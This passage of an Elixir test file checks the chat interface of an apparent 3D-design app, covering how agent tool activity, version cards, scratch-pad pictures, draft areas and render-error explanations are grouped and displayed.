      html = render_component(&Turn.line/1, turn: Map.put(turn, "live", live))
      document = LazyHTML.from_fragment(html)
      assert LazyHTML.text(LazyHTML.query(document, ".k-activity-what")) =~ "Sketching a bat"

      assert LazyHTML.text(LazyHTML.query(document, ".k-activity-detail")) =~
               "Thinking it through"

      [plain] =
        Turn.group(
          [
            e("tool", "1", %{"name" => "render", "summary" => "", "at" => "2026-10-04T10:00:00Z"})
          ],
          running: true
        )

      live = %{"phase" => "running", "tool" => "render", "target" => "", "since" => 1}
      html = render_component(&Turn.line/1, turn: Map.put(plain, "live", live))
      assert LazyHTML.query(LazyHTML.from_fragment(html), ".k-activity-detail") |> Enum.empty?()
    end

    test "a turn of only hidden calls draws nothing once it is done" do
      [turn] =
        Turn.group([e("tool", "1", %{"name" => "ask_user", "at" => "2026-10-04T10:00:00Z"})])

      assert ChatComponents.hidden?(turn)
    end
  end

  describe "versions" do
    test "a version the agent saved is a card at the end of its turn, before the answered question" do
      log = [
        e("user", "1", %{"text" => "go", "at" => "2026-10-04T10:00:00Z"}),
        e("assistant", "2", %{"text" => "Done.", "at" => "2026-10-04T10:00:30Z"}),
        e("question", "3", %{
          "text" => "Print?",
          "options" => ["Yes"],
          "at" => "2026-10-04T10:00:31Z"
        }),
        e("user", "4", %{"text" => "Yes", "at" => "2026-10-04T10:01:00Z"})
      ]

      revisions = [
        %{"n" => 3, "source" => "agent", "at" => "2026-10-04T10:00:40Z", "label" => "Done."},
        %{"n" => 2, "source" => "user", "at" => "2026-10-04T09:59:00Z", "label" => "Mine"},
        %{"n" => 1, "source" => "agent", "at" => "2026-10-04T09:00:00Z", "label" => "Before chat"}
      ]

      {entries, nil} = ChatComponents.arrange(log, revisions: revisions)

      assert Enum.map(entries, & &1["id"]) == ~w(1 2 revision-3 3 4)
      card = Enum.find(entries, &(&1["id"] == "revision-3"))
      assert %{"before" => 2, "latest" => true, "label" => "Done"} = card
    end

    test "the fit claim a version settled follows its card, mid-log and at the end" do
      turn = fn base, h ->
        [
          e("user", "#{base}", %{"text" => "go", "at" => "2026-10-04T1#{h}:00:00Z"}),
          e("assistant", "#{base + 1}", %{"text" => "Done.", "at" => "2026-10-04T1#{h}:00:30Z"}),
          e("fit_claim", "#{base + 2}", %{
            "title" => "Fit claim settled: lid",
            "at" => "2026-10-04T1#{h}:00:41Z"
          })
        ]
      end

      revisions = [
        %{"n" => 2, "source" => "agent", "at" => "2026-10-04T11:00:40Z", "label" => "Done."},
        %{"n" => 1, "source" => "agent", "at" => "2026-10-04T10:00:40Z", "label" => "Done."}
      ]

      {entries, nil} = ChatComponents.arrange(turn.(1, 0) ++ turn.(4, 1), revisions: revisions)

      assert Enum.map(entries, & &1["id"]) == ~w(1 2 revision-1 3 4 5 revision-2 6)
    end
  end

  describe "cards" do
    test "settings passed through as JSON read as words" do
      assert Cards.settings([["Settings", ~s({"enable_support":"0"})], ["Depth", "0.6 mm"]]) ==
               [{"Enable support", "off"}, {"Depth", "0.6 mm"}]
    end

    test "print facts drop the slicer" do
      assert Cards.facts("1 plate, 31 min, 9 g PLA, sliced in Bambu Studio") ==
               "1 plate · 31 min · 9 g PLA"
    end

    test "a plugin run reads as a verb on its object" do
      entry = %{"plugin" => "texture", "title" => "Surface texture", "objects" => ["stand"]}
      assert Cards.headline(entry, %{"stand" => "Stand"}) == "Textured the Stand"
      assert Cards.headline(%{entry | "plugin" => "other"}, %{}) == "Surface texture on the stand"
    end

    test "a render log in words" do
      log =
        "stand: WARNING: Ignoring unknown variable 'plaque_w' in file a.scad, line 42\nERROR: x"

      assert Cards.explain(log, %{"stand" => "Stand"}) ==
               {"The stand didn't render", "Line 42 uses plaque_w, which isn't defined."}

      assert {"The model didn't render", "Line 3 has a typo OpenSCAD can't read."} =
               Cards.explain("ERROR: Parser error in file /x/a.scad, line 3: syntax error")
    end
  end

  @tag spec: "clay.drafting_pictures.one_turn_line"
  test "pad-only and mixed runs keep one activity id and close at the last item" do
    a = %{
      "id" => "pad-a",
      "kind" => "pad_item",
      "at" => "2026-11-03T12:00:01Z",
      "pictures" => ["a.png"]
    }

    b = %{a | "id" => "pad-b", "at" => "2026-11-03T12:00:02Z"}
    [turn] = Turn.group([a, b])
    assert turn["id"] == "activity-pad-a"
    assert turn["ended"] == b["at"]
    assert turn["tools"] == []
    assert Turn.steps(turn) == []
    refute ChatComponents.hidden?(turn)
    tool = %{"id" => "tool-a", "kind" => "tool", "name" => "look", "at" => a["at"]}

    user = %{
      "id" => "user-a",
      "kind" => "user",
      "at" => "2026-11-03T12:01:00Z",
      "text" => "Again"
    }

    [mixed, ^user] = Turn.group([tool, a, b, user])
    assert mixed["id"] == "activity-tool-a"
    assert mixed["pad"]["pictures"] == 2
    assert length(mixed["tools"]) == 1
  end

  @tag spec: "clay.drafting_pictures.bounded_page"
  test "six recent items and counts stay bounded, and a closed turn sends no paths" do
    items =
      for n <- 1..200,
          do: %{
            "id" => "p#{n}",
            "kind" => "pad_item",
            "at" => "2026-11-03T12:00:01Z",
            "source" => "look",
            "pictures" => ["secret-picture-#{n}.png"]
          }

    [turn] = Turn.group(items)
    assert turn["pad"]["pictures"] == 200
    assert length(turn["pad"]["recent"]) == 6
    assert Enum.map(turn["pad"]["recent"], & &1["id"]) == Enum.map(195..200, &"p#{&1}")
    html = render_component(&Turn.line/1, turn: turn, project: %{})
    doc = LazyHTML.from_fragment(html)
    assert Enum.count(LazyHTML.query(doc, "#pad-row-activity-p1")) == 1
    assert Enum.empty?(LazyHTML.query(doc, ".k-activity-tray img"))
    refute html =~ "secret-picture"
  end

  @tag spec: "clay.drafting_areas.runaway_guard"
  test "two hundred items from twelve drafts keep bounded identities and named chapters" do
    items =
      for n <- 1..200 do
        area = rem(n - 1, 12) + 1

        %{
          "id" => "area-picture-#{n}",
          "kind" => "pad_item",
          "at" => "2026-11-03T12:00:01Z",
          "source" => "look",
          "area_id" => "draft-#{area}",
          "area_name" => "Draft #{area}",
          "pictures" => ["secret-#{n}.png"]
        }
      end

    [turn] = Turn.group(items, running: true)
    assert length(turn["pad"]["recent"]) == 6
    assert Enum.map(turn["pad"]["areas"], & &1["id"]) == Enum.map(1..8, &"draft-#{&1}")
    assert turn["pad"]["area_count"] == 12

    readded = Turn.add(turn, %{hd(items) | "id" => "again"})
    assert readded["pad"]["areas"] == turn["pad"]["areas"]
    assert readded["pad"]["area_count"] == 12

    doc =
      render_component(&Turn.line/1, turn: readded, project: %{static: "/images/"})
      |> LazyHTML.from_fragment()

    assert LazyHTML.query(doc, "#pad-tile-again") |> LazyHTML.text() =~ "Draft 1"

    assert Enum.count(LazyHTML.query(doc, "#pad-strip-activity-area-picture-1 .kc-turn-chapter")) ==
             7

    overflow = Turn.add(readded, %{Enum.at(items, 8) | "id" => "overflow"})

    doc =
      render_component(&Turn.line/1, turn: overflow, project: %{static: "/images/"})
      |> LazyHTML.from_fragment()

    assert LazyHTML.query(doc, "#pad-tile-overflow") |> LazyHTML.text() =~ "Draft 9"

    assert LazyHTML.query(doc, "#pad-tile-overflow[phx-click]") |> Enum.any?()

    doc =
      render_component(&Turn.line/1, turn: Turn.close(turn), project: %{})
      |> LazyHTML.from_fragment()

    assert LazyHTML.query(doc, "#pad-row-activity-area-picture-1")
           |> LazyHTML.text() =~ "12 drafts, 200 pictures"

    assert Enum.empty?(LazyHTML.query(doc, ".k-activity-tray img"))
  end

  test "draft tool phrases describe opening and copying and hide draft housekeeping" do
    assert Turn.phrase(%{"name" => "open_draft"}) ==
             {"Opening a draft", "Opened a draft", :edit}

    assert Turn.phrase(%{"name" => "copy_objects"}) ==
             {"Copying the parts", "Copied the parts", :edit}

    for name <- ~w(list_drafts discard_draft), do: assert(is_nil(Turn.phrase(%{"name" => name})))
  end

  @tag spec: "clay.drafting_areas.tells_drafts_apart"
  test "an empty draft keeps its named chip and explains its empty sheet" do
    html =
      render_component(&ClayWeb.Chat.Pad.sheet/1,
        pad: %{
          selected: nil,
          view: "gone",
          areas: [%{"id" => "gone", "name" => "A draft no longer open"}]
        },
        project: %{},
        items: []
      )

    doc = LazyHTML.from_fragment(html)
    assert Enum.any?(LazyHTML.query(doc, "#pad-view-gone[aria-pressed=true]"))

    assert LazyHTML.query(doc, "#pad-sheet .k-empty")
           |> LazyHTML.text() =~ "Nothing from this draft yet"
  end

  @tag spec: "clay.drafting_pictures.not_the_design"
  test "pad rows keep revision cards and the last reply in their original places" do
    user = %{"id" => "u1", "kind" => "user", "text" => "A stand", "at" => "2026-11-03T10:00:00Z"}
    tool = %{"id" => "t1", "kind" => "tool", "name" => "look", "at" => "2026-11-03T10:00:01Z"}

    reply = %{
      "id" => "a1",
      "kind" => "assistant",
      "text" => "Made the stand.",
      "at" => "2026-11-03T10:00:03Z"
    }

    next = %{
      "id" => "u2",
      "kind" => "user",
      "text" => "A lid",
      "at" => "2026-11-03T10:01:00Z"
    }

    revision = %{
      "n" => 1,
      "at" => "2026-11-03T10:00:04Z",
      "label" => "Made the stand.",
      "source" => "agent",
      "thumb_url" => nil
    }

    pad = %{
      "id" => "p1",
      "kind" => "pad_item",
      "source" => "look",
      "pictures" => [],
      "at" => "2026-11-03T10:00:02Z"
    }

    {plain, nil} = ChatComponents.arrange([user, tool, reply, next], revisions: [revision])

    {with_pad, nil} =
      ChatComponents.arrange([user, tool, pad, reply, next], revisions: [revision])

    assert Enum.map(with_pad, & &1["id"]) == Enum.map(plain, & &1["id"])
    assert Enum.map(with_pad, & &1["id"]) == ~w(u1 activity-t1 a1 revision-1 u2)

    assert Enum.find(with_pad, &(&1["kind"] == "revision")) ==
             Enum.find(plain, &(&1["kind"] == "revision"))

    assert ChatComponents.last_reply(with_pad) == ChatComponents.last_reply(plain)
    assert ChatComponents.last_reply(with_pad) == "Made the stand."
    assert Enum.count(with_pad, &(&1["kind"] == "assistant")) == 1
  end

  @tag spec: "clay.drafting_pictures.bounded_page"
  test "check-only rows count checks and report each failing item or problem note once" do
    item = %{
      "id" => "p1",
      "kind" => "pad_item",
      "source" => "check_fit",
      "at" => "2026-11-03T12:00:00Z",
      "pictures" => [],
      "check" => %{"tone" => "fail", "label" => "1 collision"}
    }

    [turn] =
      Turn.group([
        item,
        %{item | "id" => "p2", "check" => %{"tone" => "warn", "label" => "1 warning"}}
      ])

    assert turn["pad"]["problems"] == 1
    assert turn["pad"]["notes"] == 0
    doc = render_component(&Turn.line/1, turn: turn) |> LazyHTML.from_fragment()
    assert LazyHTML.query(doc, "#pad-row-activity-p1") |> LazyHTML.text() =~ "2 checks"

    assert LazyHTML.query(doc, "#pad-row-activity-p1 .k-status-text[data-tone=warn]")
           |> LazyHTML.text() =~ "1 problem"

    note = Map.merge(item, %{"id" => "p3", "note" => "problem", "text" => "The lid binds"})
    turn = Turn.add(turn, note)
    assert turn["pad"]["problems"] == 2
    assert turn["pad"]["notes"] == 1
    doc = render_component(&Turn.line/1, turn: turn) |> LazyHTML.from_fragment()
    assert LazyHTML.query(doc, "#pad-row-activity-p1") |> LazyHTML.text() =~ "1 note"

    assert LazyHTML.query(doc, "#pad-row-activity-p1 .k-status-text") |> LazyHTML.text() =~
             "2 problems"
  end

  @tag spec: "clay.studio_shell.floating"
  test "a version card keeps its thumbnail's place before the render draws it" do
    card = ChatComponents.revision_card(%{"n" => 4, "label" => "Moved the ball"}, 3, true)
    assert card["thumb_url"] == nil

    doc = render_component(&Cards.revision_card/1, entry: card) |> LazyHTML.from_fragment()
    assert Enum.count(LazyHTML.query(doc, ".kc-rev > .k-card-media")) == 1
    assert Enum.empty?(LazyHTML.query(doc, ".kc-rev .k-card-media img"))

    drawn = %{card | "thumb_url" => "/files/p/4/thumb.png"}
    doc = render_component(&Cards.revision_card/1, entry: drawn) |> LazyHTML.from_fragment()
    assert Enum.count(LazyHTML.query(doc, ".kc-rev > .k-card-media img.kc-quad")) == 1
  end
end
